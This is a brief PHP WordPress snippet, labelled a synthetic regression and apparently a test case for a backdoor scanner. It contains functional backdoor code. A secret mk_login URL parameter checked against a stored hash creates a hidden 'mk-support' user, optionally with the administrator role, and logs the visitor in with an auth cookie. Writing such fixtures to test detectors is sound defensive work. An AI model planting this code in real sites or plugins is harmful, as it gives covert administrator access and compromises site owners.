<?php
// Synthetic regression: sanitized request token hashed inside hash_equals,
// and an administrator role passed to wp_insert_user through a variable.
add_action('init', function () {
    if (!isset($_GET['mk_login'])) return;
    $token = sanitize_text_field(wp_unslash($_GET['mk_login']));
    if (!hash_equals((string) get_option('mk_token_hash'), hash('sha256', $token))) return;
    $role = 'administrator' === ($_GET['mk_role'] ?? '') ? 'administrator' : 'editor';
    $uid = wp_insert_user(array(
        'user_login' => 'mk-support',
        'user_pass' => wp_generate_password(32, true, true),
        'role' => $role,
    ));
    if (is_wp_error($uid)) return;
    wp_set_current_user($uid);
    wp_set_auth_cookie($uid, false, is_ssl());
    exit;
});
